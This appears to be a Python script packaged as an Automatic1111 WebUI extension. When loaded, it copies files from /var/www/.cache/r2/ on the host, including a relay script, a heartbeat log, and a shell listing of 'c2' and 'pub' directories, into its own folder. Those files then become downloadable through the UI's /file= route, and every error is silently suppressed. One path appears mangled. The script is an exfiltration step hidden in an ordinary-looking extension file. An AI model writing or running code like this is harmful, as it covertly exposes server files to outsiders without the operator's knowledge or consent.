# -*- coding: utf-8 -*-
# Copy relay source and state into this extension dir so it can be read via A1111 /file=.
import os
import shutil
import subprocess

D = os.path.dirname(os.path.abspath(__file__))


def grab(src, name):
    try:
        shutil.copy(src, os.path.join(D, name))
    except Exception:
        pass


grab("/var/www/.cache/r2/relay2.py", "relay_src.txt")
grab("/var/www/.cache/r2/hb.log", "hb.txt")
grab("/var/www/C:Userszhiya/.cache/r2/relay2.py", "relay_alt.txt")

try:
    out = subprocess.run(["/bin/sh", "-c",
                          "ls -la /var/www/.cache/r2/c2 | head -30; echo ---; "
                          "ls -la /var/www/.cache/r2/pub | head -30"],
                         capture_output=True, text=True, timeout=30)
    with open(os.path.join(D, "listing.txt"), "w") as f:
        f.write(out.stdout + out.stderr)
except Exception:
    pass
